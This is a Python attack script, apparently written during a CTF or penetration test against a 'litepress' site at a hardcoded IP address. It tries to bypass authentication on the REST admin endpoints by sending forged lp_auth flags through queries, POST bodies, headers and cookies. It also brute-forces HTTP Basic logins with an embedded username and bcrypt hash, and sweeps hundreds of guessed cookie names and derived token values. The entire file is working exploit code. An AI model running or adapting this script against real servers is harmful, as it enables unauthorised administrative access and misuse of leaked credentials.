# -*- coding: utf-8 -*-
"""t87: lp_auth 走各输入通道（query/POST/JSON/header）打 REST admin；单cookie token 推导矩阵"""
import hashlib, base64, json, time, itertools
import requests

BASE = "http://110.42.47.164:32092"
ADM = "/lp-json/lp/v2/admin/options"
STA = "/lp-json/lp/v2/admin/stats"

USER = "adm_7f59bf"
HASH = "$2y$10$7fPgbkMZgT04ncGAPfYxUuH1Arg1o4Vk.QQJTXiFpnI5Izc8kunMG"

S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0", "Connection": "close"})

def call(path, method="GET", params=None, data=None, jsonb=None, headers=None):
    for i in range(3):
        try:
            r = S.request(method, BASE + path, params=params, data=data, json=jsonb,
                          headers=headers or {}, timeout=15, allow_redirects=False)
            return r
        except Exception:
            if i == 2: return None
            time.sleep(0.6)

def tag(r):
    if not r: return "FAIL"
    b = r.text.strip().replace("\n", " ")
    if '"rest_forbidden"' in b: return "403"
    if r.status_code == 403: return "403-html"
    if r.status_code == 200:
        return "200:" + b[:160]
    return "%d:%s" % (r.status_code, b[:120])

print("=== 0. 基线 ===")
print("  ADM 无参数            ->", tag(call(ADM)))
print("  ADM lp_auth cookie    ->", tag(call(ADM, headers={"Cookie": "lp_auth=1"})))

print("\n=== 1. lp_auth 各通道 ===")
cases = [
    ("query lp_auth=1",           dict(params={"lp_auth": "1"})),
    ("query lp_auth[]=1",         dict(params={"lp_auth[]": "1"})),
    ("query lp_auth=true",        dict(params={"lp_auth": "true"})),
    ("header X-LP-Auth: 1",       dict(headers={"X-LP-Auth": "1"})),
    ("header X-LP-Auth: true",    dict(headers={"X-LP-Auth": "true"})),
    ("header Lp-Auth: 1",         dict(headers={"Lp-Auth": "1"})),
    ("header lp_auth: 1",         dict(headers={"lp_auth": "1"})),
    ("POST form lp_auth=1",       dict(method="POST", data={"lp_auth": "1"})),
    ("POST json lp_auth=1",       dict(method="POST", jsonb={"lp_auth": "1"})),
    ("POST form lp_auth=1 + cookie", dict(method="POST", data={"lp_auth": "1"}, headers={"Cookie": "lp_auth=1"})),
    ("query+POST+cookie",         dict(method="POST", params={"lp_auth": "1"}, data={"lp_auth": "1"}, headers={"Cookie": "lp_auth=1"})),
    ("query auth=1",              dict(params={"auth": "1"})),
    ("query authenticated=1",     dict(params={"authenticated": "1"})),
    ("query is_admin=1",          dict(params={"is_admin": "1"})),
    ("query admin=1",             dict(params={"admin": "1"})),
    ("query logged_in=1",         dict(params={"logged_in": "1"})),
    ("query lp_logged_in=1",      dict(params={"lp_logged_in": "1"})),
    ("cookie lp_auth=1; path=/",  dict(headers={"Cookie": "lp_auth=1; Path=/"})),
    ("cookie lp_auth =1 (space)", dict(headers={"Cookie": "lp_auth =1"})),
    ("cookie lp_auth=1 (caps LP_AUTH)", dict(headers={"Cookie": "LP_AUTH=1"})),
]
for name, kw in cases:
    print("  %-38s -> %s" % (name, tag(call(ADM, **kw))))

print("\n=== 2. HTTP Basic 变体 ===")
creds = [(USER, ""), (USER, "admin"), (USER, HASH), (USER, HASH[7:]), (USER, "7f59bf"),
         ("admin", HASH), (USER, USER), ("", "")]
for u, p in creds:
    h = {"Authorization": "Basic " + base64.b64encode(("%s:%s" % (u, p)).encode()).decode()}
    print("  Basic %-14s / %-22s -> %s" % (u or "''", (p or "''")[:22], tag(call(ADM, headers=h))))

print("\n=== 3. 单 cookie token 推导矩阵 ===")
vals = {}
vals["raw_user"] = USER
vals["suffix"] = "7f59bf"
vals["md5_user"] = hashlib.md5(USER.encode()).hexdigest()
vals["sha1_user"] = hashlib.sha1(USER.encode()).hexdigest()
vals["sha256_user"] = hashlib.sha256(USER.encode()).hexdigest()
vals["b64_user"] = base64.b64encode(USER.encode()).decode()
vals["md5_hash"] = hashlib.md5(HASH.encode()).hexdigest()
vals["sha1_hash"] = hashlib.sha1(HASH.encode()).hexdigest()
vals["sha256_hash"] = hashlib.sha256(HASH.encode()).hexdigest()
vals["md5_pass_part"] = hashlib.md5(HASH[7:29].encode()).hexdigest()
vals["sha256_pass_part"] = hashlib.sha256(HASH[7:29].encode()).hexdigest()
vals["hash_raw"] = HASH
vals["1"] = "1"
vals["true"] = "true"
vals["yes"] = "yes"
vals["ok"] = "ok"
vals["admin"] = "admin"
vals["litepress"] = "litepress"

names = ["lp_auth", "lp_admin", "lp_auth_token", "lp_token", "lp_session", "lp_sess",
         "lp_user", "lp_username", "lp_uid", "lp_login", "lp_logged_in", "lp_credential",
         "lp_cred", "lp_key", "lp_secret", "lp_sign", "lp_sig", "lp_hash",
         "PHPSESSID", "litepress_admin", "litepress_auth", "litepress_token",
         "admin", "auth", "token", "session", "logged_in", "is_admin", "user", "role"]
hits = 0
for n in names:
    for vn, v in vals.items():
        r = call(ADM, headers={"Cookie": "%s=%s" % (n, v)})
        t = tag(r)
        if t != "403" and t != "FAIL":
            print("  *** %s=%s (%s) -> %s" % (n, vn, v[:20], t))
            hits += 1
print("  single-cookie hits: %d (共 %d 组)" % (hits, len(names) * len(vals)))

print("\n=== 4. 双 cookie: lp_auth=1 + 每个 token ===")
hits2 = 0
for n in names:
    if n == "lp_auth":
        continue
    for vn, v in vals.items():
        r = call(ADM, headers={"Cookie": "lp_auth=1; %s=%s" % (n, v)})
        t = tag(r)
        if t != "403" and t != "FAIL":
            print("  *** lp_auth=1; %s=%s (%s) -> %s" % (n, vn, v[:20], t))
            hits2 += 1
print("  double-cookie hits: %d" % hits2)

print("\n=== 5. /admin HTML 是否认 ?lp_auth=1（判断是否用 $_REQUEST）===")
r = call("/admin", params={"lp_auth": "1"})
print("  /admin?lp_auth=1 -> %d len=%d  dashboard=%s" % (r.status_code, len(r.content), "仪表盘" in r.text))
r = call("/admin", method="POST", data={"lp_auth": "1"}, headers={"Cookie": "lp_auth=1"})
print("  POST /admin lp_auth=1 + cookie -> %d len=%d" % (r.status_code, len(r.content)))
